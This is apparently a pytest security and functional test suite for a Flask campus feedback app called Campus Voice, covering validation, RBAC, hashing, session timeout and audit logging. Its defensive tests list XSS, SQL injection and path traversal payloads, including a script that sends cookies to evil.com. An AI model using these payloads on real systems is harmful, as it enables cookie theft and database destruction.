"""
Comprehensive Security and Functional Test Suite for Campus Voice.
Tests all functional requirements and security controls:
1. Validate name and email.
2. Limit feedback length.
3. Reject suspicious input.
4. Role-based authorization (RBAC: User vs Admin).
5. Password hashing (PBKDF2/scrypt, salted, no plaintext).
6. Parameterized SQL queries.
7. Session timeout (15 minutes idle timeout).
8. Administrative audit logging (admin_audit.log).
9. Generic error messages ("Unable to process your request. Please try again later.")
"""

import logging
import os
import re
import sqlite3
import time
from logging.handlers import RotatingFileHandler
import pytest
from werkzeug.security import check_password_hash

import app as feedback_app
import security
from security import (
    is_suspicious_input,
    validate_name,
    validate_email,
    validate_password,
    validate_feedback,
    MIN_FEEDBACK_LENGTH,
    MAX_FEEDBACK_LENGTH,
)


@pytest.fixture(autouse=True)
def reset_rate_limiter():
    """Clear in-memory rate limiter before and after each test."""
    security.FAILED_ATTEMPTS.clear()
    yield
    security.FAILED_ATTEMPTS.clear()


@pytest.fixture
def client(tmp_path, monkeypatch):
    """Create an isolated test client with a temporary database and log directory."""
    test_db = str(tmp_path / "test_feedback.db")
    test_logs = str(tmp_path / "logs")
    os.makedirs(test_logs, exist_ok=True)

    monkeypatch.setattr(feedback_app, "DB_PATH", test_db)
    monkeypatch.setattr(feedback_app, "LOGS_DIR", test_logs)

    # Helper to reconfigure a logger to point to the test temp directory
    def reconfigure_logger(logger, log_filename):
        for h in list(logger.handlers):
            h.close()
            logger.removeHandler(h)
        file_path = os.path.join(test_logs, log_filename)
        handler = logging.FileHandler(file_path, encoding="utf-8")
        formatter = logging.Formatter("%(asctime)s [%(levelname)s] %(message)s", datefmt="%Y-%m-%d %H:%M:%S")
        handler.setFormatter(formatter)
        logger.addHandler(handler)
        logger.setLevel(logging.INFO)
        return handler

    error_handler = reconfigure_logger(feedback_app.error_logger, "error.log")
    audit_handler = reconfigure_logger(feedback_app.audit_logger, "admin_audit.log")

    # Configure Flask app for testing
    feedback_app.app.config.update(
        TESTING=True,
        SECRET_KEY="test-secret-key-32-bytes-long-for-testing",
        WTF_CSRF_ENABLED=False,
    )

    # Initialize DB with known admin credentials
    feedback_app.init_db(force_admin_password="Admin@College2026!")

    with feedback_app.app.test_client() as test_client:
        yield test_client

    # Clean up file handlers
    error_handler.close()
    audit_handler.close()
    feedback_app.error_logger.removeHandler(error_handler)
    feedback_app.audit_logger.removeHandler(audit_handler)


def get_csrf_token(client):
    """Retrieve active CSRF token from the session or generate one."""
    with client.session_transaction() as sess:
        if "csrf_token" not in sess:
            sess["csrf_token"] = feedback_app.generate_csrf_token()
        return sess["csrf_token"]


# =============================================================================
# 1. Input Validation Tests (Name, Email, Password)
# =============================================================================

def test_validate_name():
    # Valid names
    assert validate_name("John Doe")[0] is True
    assert validate_name("Mary-Jane O'Connor")[0] is True
    assert validate_name("Dr. A. P. J. Abdul Kalam")[0] is True

    # Invalid names
    assert validate_name("")[0] is False  # Empty
    assert validate_name("A")[0] is False  # Too short (< 2)
    assert validate_name("A" * 65)[0] is False  # Too long (> 60)
    assert validate_name("John123")[0] is False  # Contains numbers
    assert validate_name("<script>")[0] is False  # Suspicious / HTML


def test_validate_email():
    # Valid emails
    assert validate_email("student@college.edu")[0] is True
    assert validate_email("user.name+tag@domain.co.in")[0] is True

    # Invalid emails
    assert validate_email("")[0] is False  # Empty
    assert validate_email("invalid-email")[0] is False  # No @
    assert validate_email("@domain.com")[0] is False  # Missing local part
    assert validate_email("user@.com")[0] is False  # Invalid domain
    assert validate_email(("a" * 115) + "@college.edu")[0] is False  # Too long (> 120)
    assert validate_email("user<script>@college.edu")[0] is False  # Suspicious


def test_validate_password():
    # Valid passwords
    assert validate_password("SecurePass123")[0] is True
    assert validate_password("Passw0rd!")[0] is True

    # Invalid passwords
    assert validate_password("short1")[0] is False  # < 8 chars
    assert validate_password("alllowercaseletters")[0] is False  # No digit
    assert validate_password("1234567890")[0] is False  # No letter
    assert validate_password("A" * 130 + "1")[0] is False  # > 128 chars


# =============================================================================
# 2. Feedback Length Limiting Tests
# =============================================================================

def test_validate_feedback_length():
    valid_text = "This is a detailed feedback note about library facilities."
    assert validate_feedback("Library", valid_text)[0] is True

    # Too short (< 10)
    assert validate_feedback("Library", "Short")[0] is False

    # Too long (> 500)
    assert validate_feedback("Library", "A" * 501)[0] is False

    # Invalid category
    assert validate_feedback("NonExistentCategory", valid_text)[0] is False


# =============================================================================
# 3. Suspicious Input Rejection Tests
# =============================================================================

def test_suspicious_input_detection():
    # XSS Payloads
    assert is_suspicious_input("<script>alert('XSS')</script>") is True
    assert is_suspicious_input("<iframe src='evil.com'></iframe>") is True
    assert is_suspicious_input("<img src=x onerror=alert(1)>") is True
    assert is_suspicious_input("javascript:alert(1)") is True
    assert is_suspicious_input("<svg onload=alert(1)>") is True

    # SQL Injection Payloads
    assert is_suspicious_input("' OR '1'='1") is True
    assert is_suspicious_input("admin' --") is True
    assert is_suspicious_input("1; DROP TABLE users;") is True
    assert is_suspicious_input("UNION SELECT null, username, password FROM users") is True

    # Null bytes & Directory traversal
    assert is_suspicious_input("payload\x00extra") is True
    assert is_suspicious_input("../../etc/passwd") is True

    # Clean text
    assert is_suspicious_input("The air conditioning in lecture hall 3 is not working.") is False


# =============================================================================
# 4. User Registration, Password Hashing & Parameterized SQL
# =============================================================================

def test_user_registration_success(client):
    csrf = get_csrf_token(client)
    res = client.post("/register", data={
        "csrf_token": csrf,
        "name": "Alice Smith",
        "email": "alice@college.edu",
        "password": "Password123",
    }, follow_redirects=True)

    assert res.status_code == 200
    assert b"Account registered successfully" in res.data

    # Verify password was hashed and never stored in plaintext
    conn = sqlite3.connect(feedback_app.DB_PATH)
    conn.row_factory = sqlite3.Row
    user = conn.execute("SELECT * FROM users WHERE email = ?", ("alice@college.edu",)).fetchone()
    conn.close()

    assert user is not None
    assert user["name"] == "Alice Smith"
    assert user["password_hash"] != "Password123"
    assert check_password_hash(user["password_hash"], "Password123") is True
    assert user["role"] == "user"


def test_registration_rejects_duplicate_email_without_leaking_schema(client):
    csrf = get_csrf_token(client)
    # Register once
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Bob Jones",
        "email": "bob@college.edu",
        "password": "Password123",
    })

    # Register duplicate
    res = client.post("/register", data={
        "csrf_token": csrf,
        "name": "Bob Jones Duplicate",
        "email": "bob@college.edu",
        "password": "Password123",
    })

    assert res.status_code == 400
    # Must be generic - no sqlite3.IntegrityError or table constraint leakage
    assert b"We were unable to create an account with these details." in res.data
    assert b"sqlite3" not in res.data
    assert b"UNIQUE constraint" not in res.data


def test_registration_rejects_suspicious_input(client):
    csrf = get_csrf_token(client)
    res = client.post("/register", data={
        "csrf_token": csrf,
        "name": "<script>alert('pwned')</script>",
        "email": "hacker@college.edu",
        "password": "Password123",
    })

    assert res.status_code == 400
    assert b"restricted patterns" in res.data or b"invalid" in res.data


# =============================================================================
# 5. User Feedback Submission & View Own Feedback Only
# =============================================================================

def test_user_submit_and_view_own_feedback(client):
    # Register and login User 1 (Alice)
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Alice Brown",
        "email": "alice_brown@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "alice_brown@college.edu",
        "password": "Password123",
    })

    # Submit feedback as Alice
    csrf = get_csrf_token(client)
    res = client.post("/feedback", data={
        "csrf_token": csrf,
        "category": "Library",
        "message": "Alice's note: Please extend library hours on weekends.",
    }, follow_redirects=True)

    assert res.status_code == 200
    assert b"Thank you! Your feedback has been submitted." in res.data
    assert b"Alice&#39;s note: Please extend library hours on weekends." in res.data or b"Alice's note" in res.data

    # Log out Alice
    csrf = get_csrf_token(client)
    client.post("/logout", data={"csrf_token": csrf})

    # Register and login User 2 (Bob)
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Bob Davis",
        "email": "bob_davis@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "bob_davis@college.edu",
        "password": "Password123",
    })

    # Bob's dashboard should NOT show Alice's feedback
    res = client.get("/dashboard")
    assert b"Alice&#39;s note" not in res.data and b"Alice's note" not in res.data
    assert b"submitted anything yet" in res.data


def test_feedback_submission_rejects_suspicious_script(client):
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Charlie Test",
        "email": "charlie@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "charlie@college.edu",
        "password": "Password123",
    })

    csrf = get_csrf_token(client)
    res = client.post("/feedback", data={
        "csrf_token": csrf,
        "category": "Academics",
        "message": "<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>",
    }, follow_redirects=True)

    assert res.status_code == 200
    assert b"forbidden characters or script patterns" in res.data


# =============================================================================
# 6. Administrator Roles, Audit Logging & Deleting Feedback
# =============================================================================

def test_admin_login_and_view_all_feedback_with_audit_log(client):
    # Submit a feedback as a user first
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "David Miller",
        "email": "david@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "david@college.edu",
        "password": "Password123",
    })
    csrf = get_csrf_token(client)
    client.post("/feedback", data={
        "csrf_token": csrf,
        "category": "Facilities",
        "message": "Water cooler in block B needs maintenance.",
    })
    client.post("/logout", data={"csrf_token": csrf})

    # Admin Login
    csrf = get_csrf_token(client)
    res = client.post("/login", data={
        "csrf_token": csrf,
        "email": "admin@college.edu",
        "password": "Admin@College2026!",
    }, follow_redirects=True)

    assert res.status_code == 200
    assert b"All feedback" in res.data
    assert b"Water cooler in block B needs maintenance." in res.data
    assert b"David Miller" in res.data

    # Check that ADMIN_LOGIN was recorded in admin_audit.log
    for h in feedback_app.audit_logger.handlers:
        h.flush()
    audit_file = os.path.join(feedback_app.LOGS_DIR, "admin_audit.log")
    with open(audit_file, "r", encoding="utf-8") as f:
        audit_content = f.read()

    assert "ADMIN_LOGIN" in audit_content
    assert "admin@college.edu" in audit_content
    assert "ADMIN_VIEW_FEEDBACK" in audit_content


def test_admin_delete_inappropriate_feedback(client):
    # User submits inappropriate feedback
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Eve Spammer",
        "email": "eve@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "eve@college.edu",
        "password": "Password123",
    })
    csrf = get_csrf_token(client)
    client.post("/feedback", data={
        "csrf_token": csrf,
        "category": "Other",
        "message": "Inappropriate spam message to be deleted by admin.",
    })
    client.post("/logout", data={"csrf_token": csrf})

    # Retrieve feedback ID
    conn = sqlite3.connect(feedback_app.DB_PATH)
    conn.row_factory = sqlite3.Row
    fb = conn.execute("SELECT id FROM feedback WHERE message LIKE '%Inappropriate%'").fetchone()
    conn.close()
    assert fb is not None
    fb_id = fb["id"]

    # Admin logs in and deletes the feedback
    csrf = get_csrf_token(client)
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "admin@college.edu",
        "password": "Admin@College2026!",
    })
    csrf = get_csrf_token(client)
    del_res = client.post(f"/admin/delete/{fb_id}", data={"csrf_token": csrf}, follow_redirects=True)

    assert del_res.status_code == 200
    assert b"Feedback deleted permanently." in del_res.data
    assert b"Inappropriate spam message" not in del_res.data

    # Verify audit log recorded deletion
    for h in feedback_app.audit_logger.handlers:
        h.flush()
    audit_file = os.path.join(feedback_app.LOGS_DIR, "admin_audit.log")
    with open(audit_file, "r", encoding="utf-8") as f:
        audit_content = f.read()

    assert "ADMIN_DELETE_FEEDBACK" in audit_content
    assert f"feedback_id={fb_id}" in audit_content
    assert "status=DELETED" in audit_content


# =============================================================================
# 7. Role-Based Authorization (RBAC) Enforcement
# =============================================================================

def test_rbac_unauthenticated_access_redirects_to_login(client):
    res_dash = client.get("/dashboard")
    assert res_dash.status_code == 302
    assert "/login" in res_dash.headers["Location"]

    res_admin = client.get("/admin")
    assert res_admin.status_code == 302
    assert "/login" in res_admin.headers["Location"]


def test_rbac_user_denied_admin_access_with_403(client):
    # Log in as regular user
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Frank White",
        "email": "frank@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "frank@college.edu",
        "password": "Password123",
    })

    # Attempt to access admin dashboard
    res_admin = client.get("/admin")
    assert res_admin.status_code == 403
    assert b"You do not have permission to access this resource." in res_admin.data

    # Attempt to delete feedback as regular user
    csrf = get_csrf_token(client)
    res_delete = client.post("/admin/delete/1", data={"csrf_token": csrf})
    assert res_delete.status_code == 403

    # Check RBAC violation audit log
    for h in feedback_app.audit_logger.handlers:
        h.flush()
    audit_file = os.path.join(feedback_app.LOGS_DIR, "admin_audit.log")
    with open(audit_file, "r", encoding="utf-8") as f:
        audit_content = f.read()
    assert "RBAC_VIOLATION" in audit_content


# =============================================================================
# 8. Session Inactivity Timeout (15 Minutes)
# =============================================================================

def test_session_inactivity_timeout(client):
    csrf = get_csrf_token(client)
    client.post("/register", data={
        "csrf_token": csrf,
        "name": "Grace Hopper",
        "email": "grace@college.edu",
        "password": "Password123",
    })
    client.post("/login", data={
        "csrf_token": csrf,
        "email": "grace@college.edu",
        "password": "Password123",
    })

    # Verify authenticated
    dash_res = client.get("/dashboard")
    assert dash_res.status_code == 200

    # Simulate 16 minutes of inactivity
    with client.session_transaction() as sess:
        sess["last_active"] = time.time() - (16 * 60)

    # Next request should trigger timeout and redirect to login
    timeout_res = client.get("/dashboard", follow_redirects=True)
    assert timeout_res.status_code == 200
    assert b"Your session expired after 15 minutes of inactivity." in timeout_res.data


# =============================================================================
# 9. Generic Error Messages & No Information Leakage
# =============================================================================

def test_generic_error_message_on_database_error(client, monkeypatch):
    """
    Ensure that when an unexpected database exception occurs:
    1. Generic error message is displayed:
       'Unable to process your request.'
       'Please try again later.'
    2. Detailed error (e.g., Table does not exist at localhost:3306) is NOT exposed in the response.
    3. Detailed error is written to logs/error.log.
    """
    def mock_broken_db():
        raise sqlite3.OperationalError("Table feedback does not exist at localhost:3306")

    # Monkeypatch get_db to simulate severe DB error
    monkeypatch.setattr(feedback_app, "get_db", mock_broken_db)

    csrf = get_csrf_token(client)
    res = client.post("/register", data={
        "csrf_token": csrf,
        "name": "Test Failure",
        "email": "test_failure@college.edu",
        "password": "Password123",
    })

    assert res.status_code == 500

    # Strictly check the prompt's mandated text:
    # "Unable to process your request. Please try again later."
    assert b"Unable to process your request." in res.data
    assert b"Please try again later." in res.data

    # Strictly verify NO technical database details leak
    assert b"localhost:3306" not in res.data
    assert b"OperationalError" not in res.data
    assert b"Table feedback does not exist" not in res.data
    assert b"Traceback" not in res.data

    # Verify that the full details were recorded in error.log instead
    for h in feedback_app.error_logger.handlers:
        h.flush()
    error_file = os.path.join(feedback_app.LOGS_DIR, "error.log")
    with open(error_file, "r", encoding="utf-8") as f:
        error_content = f.read()

    assert "Table feedback does not exist at localhost:3306" in error_content
    assert "REGISTRATION_DB_ERROR" in error_content
